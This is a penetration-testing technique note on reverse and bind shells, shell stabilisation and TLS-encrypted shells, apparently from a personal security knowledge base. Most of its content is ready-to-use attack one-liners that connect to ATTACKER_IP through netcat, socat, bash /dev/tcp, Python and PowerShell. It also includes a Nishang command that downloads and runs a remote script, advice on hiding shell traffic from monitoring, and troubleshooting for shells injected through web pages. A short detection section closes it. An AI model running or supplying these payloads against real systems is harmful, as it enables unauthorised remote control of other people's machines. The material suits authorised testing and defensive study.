---
title: "Shells and Listeners"
created: 2026-11-16
updated: 2026-12-25
type: technique
tags: [technique, exploitation, shells, netcat, socat]
---

# Shells and Listeners

How to catch, stabilise, and encrypt remote shells after gaining code execution.

---

## Reverse vs. Bind Shells

| | Reverse Shell | Bind Shell |
|--|--------------|------------|
| **Who listens** | You (attacker) | Target |
| **Who connects** | Target connects back to you | You connect to target |
| **Firewall** | Works when outbound is allowed (most common) | Works when inbound is allowed |
| **NAT** | Works behind NAT (target initiates outbound) | Blocked by NAT without port forwarding |
| **Usage** | Default choice | Backup when outbound is blocked |

![Bind shell: the target listens, you connect to its port, and the firewall blocks the new connection from outside.](../Attachments/figures/bind-shell-blocked.svg)

![Reverse shell: you listen, the target connects out to you, the firewall lets it pass, and you get the shell.](../Attachments/figures/reverse-shell-allowed.svg)

---

## Netcat

### Listener (attacker)

```bash
nc -lvnp 4444
```

- `-l` — listen
- `-v` — verbose (show connection info)
- `-n` — numeric only (skip DNS)
- `-p` — port

Ports from 1024 up don't need root. Lower ones (80, 443, 53) do, but outbound firewalls are more likely to allow them.

There are several netcat versions. `nc -h` tells you which one you have:

| Version | `-e` | Bind Shell Syntax |
|---------|------|-------------------|
| OpenBSD (`netcat-openbsd`, default on Debian and Ubuntu) | No | `nc -lvnp 8080` or `nc -lvn 8080` |
| Traditional (`netcat-traditional`) | Yes | `nc -lvnp 8080 -e /bin/bash` |
| Ncat (from Nmap) | Yes, plus `--ssl` | `ncat -lvnp 8080 -e /bin/bash` |

### Reverse shell (target → attacker)

```bash
nc ATTACKER_IP 4444 -e /bin/bash
```

### Bind shell (target listens, attacker connects)

```bash
# Target
nc -lvnp 8080 -e /bin/bash

# Attacker
nc TARGET_IP 8080
```

### Named pipe workaround (when -e is unavailable)

OpenBSD netcat doesn't have `-e` (`invalid option -- 'e'`). Use a named pipe instead:

```bash
# Reverse shell (no -e)
mkfifo /tmp/f; nc ATTACKER_IP 4444 < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f

# Bind shell (no -e)
mkfifo /tmp/f; nc -lvnp 8080 < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```

The named pipe creates a circular data flow: netcat passes commands to the shell, shell output flows back through the pipe to netcat.

![Your command goes through netcat and an ordinary pipe to the shell. The output goes through the named pipe back into netcat and to you.](../Attachments/figures/shell-loop-named-pipe.svg)

---

## Socat

### Basic reverse shell

```bash
# Listener (attacker)
socat TCP-L:443 -

# Connection (target — Linux)
socat TCP:ATTACKER_IP:443 EXEC:"bash -li"

# Connection (target — Windows)
socat TCP:ATTACKER_IP:443 EXEC:powershell.exe,pipes
```

Windows needs `,pipes` for proper I/O handling.

### Basic bind shell

```bash
# Target
socat TCP-L:8080 EXEC:"bash -li"

# Attacker
socat TCP:TARGET_IP:8080 -
```

### Fully interactive TTY shell

```bash
# Listener (attacker)
socat TCP-L:5555 FILE:`tty`,raw,echo=0

# Connection (target)
socat TCP:ATTACKER_IP:5555 EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

Target-side options: `pty` (pseudo-terminal), `stderr` (forward errors), `sigint` (Ctrl+C handling), `setsid` (job control), `sane` (standard terminal settings).

---

## Shell Stabilisation

### What Is Missing in a Raw Shell

A fresh netcat shell has no terminal on the target side: `tty` answers `not a tty`. That is why `sudo` stops with `a terminal is required to read the password`, `ssh` refuses to allocate a terminal, tab completion is missing, and **Ctrl+C ends your listener instead of the hung command**.

![Raw shell: your own terminal handles Ctrl+C and stops netcat, so the shell is gone.](../Attachments/figures/ctrl-c-raw-shell.svg)

Two separate repairs fix it. `pty.spawn` creates a terminal on the target. `stty raw -echo` makes your own terminal hand every key through untouched. After only the first one you have a prompt, but Ctrl+C still kills the connection.

![Stabilised shell: the key travels through netcat and the terminal on the target interrupts only the program that runs there.](../Attachments/figures/ctrl-c-stabilised-shell.svg)

### Python + stty recipe

```bash
# 1. Note your terminal size (on attacker, before catching shell)
stty size                    # e.g., 50 220

# 2. Catch the shell
nc -lvnp 4444

# 3. Spawn a TTY (in the raw shell)
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 4. Set terminal type
export TERM=xterm

# 5. Background the shell
# Press Ctrl+Z

# 6. Fix your local terminal and resume, on one line (on attacker)
stty raw -echo; fg

# 7. Press Enter once if no prompt appears

# 8. Set dimensions (in the remote shell)
stty rows 50 cols 220
```

No Python on the target? `script -qc /bin/bash /dev/null` also gives a TTY.

If your terminal breaks after the shell dies: type `reset` + Enter (blind), or `stty sane`.

### rlwrap (enhanced netcat)

```bash
rlwrap nc -lvnp 4444
```

Adds command history (up/down arrows) and basic tab completion. Combine with the Python stabilisation steps above.

Getting files onto the target and back, with and without `curl`, is in [[File Transfers]].

---

## Encrypted Shells (socat + SSL)

Wraps shell traffic in TLS, so network monitoring can't read the commands. It isn't invisible: a self-signed certificate, no HTTP inside, and a long-lived session still stand out.

### Generate certificate (one time, on attacker)

```bash
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 365 -out shell.crt -subj "/CN=example.com"
cat shell.key shell.crt > shell.pem
```

### Encrypted reverse shell

```bash
# Listener (attacker)
socat OPENSSL-LISTEN:443,cert=shell.pem,verify=0 -

# Connection (target)
socat OPENSSL:ATTACKER_IP:443,verify=0 EXEC:"bash -li"
```

`verify=0` disables certificate verification (needed for self-signed certs).

### Encrypted + fully interactive TTY

```bash
# Listener (attacker)
socat OPENSSL-LISTEN:443,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0

# Connection (target)
socat OPENSSL:ATTACKER_IP:443,verify=0 EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

Port 443 is a good choice, because TLS is expected there and it is rarely blocked outbound.

---

## Script-Based Reverse Shells (no netcat needed)

### Bash TCP

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

Uses bash's `/dev/tcp` redirection, which bash handles itself, so no such file exists on disk. Not available on all bash builds.

The line must be run **by bash**. Injected commands often go through `/bin/sh`, and `dash` fails with `Bad fd number`. Wrap it:

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

### Python

```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'
```

### PowerShell (.NET TCPClient)

```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

This short form hides error messages, and one command that throws an error ends it. [[Windows Shells]] explains the loop and has a version without these two problems.

### Nishang (PowerShell framework)

Download `Invoke-PowerShellTcp.ps1` from nishang, serve it, and execute on target:

```powershell
powershell iex (New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:8000/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ATTACKER_IP -Port 4444
```

### Payload selection strategy

| Factor | What to Check |
|--------|--------------|
| Target OS | Windows → PowerShell. Linux → bash, python, netcat |
| Available interpreters | `which bash python3 perl ruby php nc socat` |
| Netcat version | Has `-e`? Use it. Doesn't? Named pipe workaround |
| Network restrictions | Try different ports (80, 443, 53). Try different protocols |
| Detection concerns | PowerShell is heavily monitored on modern Windows |

Bookmark [revshells.com](https://www.revshells.com/) for quick one-liners in any language.

---

## When No Shell Arrives

Don't try the next ten one-liners at random. Find out **which step** fails:

![First check whether the command runs at all, then whether a packet arrives at your side, then whether the connection stays open, then whether the shell answers](../Attachments/figures/shell-no-connection.svg)

**1. Does your command run?** Use one whose effect you can see without a connection: `sleep 10` delays the answer, `id > /tmp/x` leaves a file.

**2. Does anything reach you?** Watch the network and not only the listener:

```bash
sudo tcpdump -ni tun0 'tcp port 4444 or icmp'
```

**3. Read the symptom:**

| What you see | Usual reason |
|--------------|--------------|
| No packet at all | Outbound port blocked. Try 443, 80, 53. Or the address is wrong: on a VPN it is the one of `tun0` |
| A packet, but no connection in netcat | Your own firewall, or the listener runs on another port or address |
| Connects and closes at once | The program after the connection doesn't exist or fails. Write `/bin/sh` instead of `/bin/bash`, check `which` |
| `Bad fd number` or `Syntax error` | The line was run by `sh` and not by `bash`. Wrap it in `bash -c '...'` |
| Connects, but no prompt | Often fine. Type `id`. A shell without a terminal shows no prompt |
| Works for a minute, then ends | The parent was stopped, for example a web request with a time limit. Start it with `setsid` or `nohup ... &` |
| Works by hand, not through the web page | Special characters were lost. `&`, `+` and `;` need URL encoding, or send the command as Base64 |

If nothing gets out on any port, turn it round: a bind shell, a [[Web Shells|web shell]] that works inside the requests you can already make, or a tunnel over the web port, see [[Chisel]].

---

## Detection

- A shell or interpreter whose standard input and output are a **network socket**: `ls -l /proc/<pid>/fd` shows `0`, `1`, and `2` pointing to the same `socket:[...]`.
- A web server or database process that starts `sh`, `bash`, `cmd.exe`, or `powershell.exe`.
- Outbound connections from servers that normally only accept them: `ss -tpn state established`.
- Restricting outbound traffic from servers stops most reverse shells.

---

## Related Notes

- [[Windows Shells]] — PowerShell, ConPTY and what Windows records
- [[File Transfers]] — tools in, results out
- [[Restricted Shells]] — when the account only has a limited shell
- [[Web Shells]] — PHP, ASP, JSP webshells for HTTP-based access
- [[Post-Shell Actions]] — credential hunting, account creation after getting a shell
- [[Msfvenom]] — generating payloads with Metasploit
- [[Meterpreter]] — advanced post-exploitation shell
- [[Linux Processes]] — how to recognize a remote shell by its open files

## References

- [Bash manual: Redirections, /dev/tcp](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
- [Linux manual: ss(8)](https://man7.org/linux/man-pages/man8/ss.8.html)
